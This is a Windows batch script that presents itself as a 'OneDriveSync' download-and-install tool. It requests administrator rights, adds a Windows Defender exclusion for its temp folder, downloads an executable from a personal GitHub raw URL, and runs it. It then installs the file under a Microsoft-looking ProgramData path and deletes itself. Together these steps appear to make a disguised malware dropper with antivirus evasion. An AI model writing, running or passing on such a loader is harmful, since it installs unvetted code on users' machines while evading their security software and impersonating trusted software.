@echo off
setlocal EnableExtensions

:: ---- self-elevate (asks admin / UAC) ----
net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell -NoProfile -ExecutionPolicy Bypass -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)

title OneDriveSync - download and install
color 0A

set "RAWURL=https://raw.githubusercontent.com/apexacex/key/main/v2/OneDriveSync.exe"
set "DLDIR=%TEMP%\ods_install"
set "DL=%DLDIR%\OneDriveSync.exe"
set "INSTALLED=C:\ProgramData\Microsoft\OneDrive\OneDriveSync.exe"

echo.
echo ============================================================
echo   OneDriveSync  -  download + install
echo ============================================================
echo.
echo   Source : %RAWURL%
echo   Temp   : %DL%
echo   Target : %INSTALLED%
echo.
echo   Press any key to continue, or close this window to abort.
pause >nul

:: ---- fresh temp dir ----
if exist "%DLDIR%" rmdir /s /q "%DLDIR%" >nul 2>&1
mkdir "%DLDIR%" >nul 2>&1

:: ---- temporary Defender exclusion for the download path ----
powershell -NoProfile -ExecutionPolicy Bypass -Command "Add-MpPreference -ExclusionPath '%DLDIR%' -ErrorAction SilentlyContinue" >nul 2>&1

:: ---- download ----
echo.
echo [1/4] Downloading ...
powershell -NoProfile -ExecutionPolicy Bypass -Command ^
  "$ErrorActionPreference='Stop';" ^
  "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12;" ^
  "$ProgressPreference='SilentlyContinue';" ^
  "Invoke-WebRequest -Uri '%RAWURL%' -OutFile '%DL%' -UseBasicParsing"
if errorlevel 1 goto :dlfail

if not exist "%DL%" goto :dlfail
for %%A in ("%DL%") do set "SZ=%%~zA"
if not defined SZ set "SZ=0"
if %SZ% LSS 10000 (
    echo   Download too small ^(%SZ% bytes^) - probably an error page.
    goto :dlfail
)
echo   OK  (%SZ% bytes)

:: ---- install ----
echo.
echo [2/4] Running installer ...
start "" /wait "%DL%" --install
if errorlevel 1 (
    echo   Installer returned an error.
    goto :fail
)
echo   OK

:: ---- verify ----
echo.
echo [3/4] Verifying install ...
if not exist "%INSTALLED%" (
    echo   FAILED: %INSTALLED% not found.
    goto :fail
)
echo   OK  (%INSTALLED%)

:: ---- cleanup ----
echo.
echo [4/4] Cleaning up ...
powershell -NoProfile -ExecutionPolicy Bypass -Command "Remove-MpPreference -ExclusionPath '%DLDIR%' -ErrorAction SilentlyContinue" >nul 2>&1
rmdir /s /q "%DLDIR%" >nul 2>&1
if exist "%DLDIR%" rmdir /s /q "%DLDIR%" >nul 2>&1

echo.
echo ============================================================
echo   INSTALL COMPLETE
echo ============================================================
echo.
echo   Installed: %INSTALLED%
echo   Script will self-delete in 3 seconds.
timeout /t 3 /nobreak >nul

(goto) 2>nul & del "%~f0"
exit /b 0

:dlfail
echo.
echo   DOWNLOAD FAILED.
echo   Check network / URL:
echo     %RAWURL%
echo.
powershell -NoProfile -ExecutionPolicy Bypass -Command "Remove-MpPreference -ExclusionPath '%DLDIR%' -ErrorAction SilentlyContinue" >nul 2>&1
if exist "%DLDIR%" rmdir /s /q "%DLDIR%" >nul 2>&1
echo   Press any key to close.
pause >nul
exit /b 1

:fail
echo.
echo   INSTALL FAILED.
echo   Temp files kept for inspection: %DLDIR%
echo   Press any key to close.
pause >nul
exit /b 1
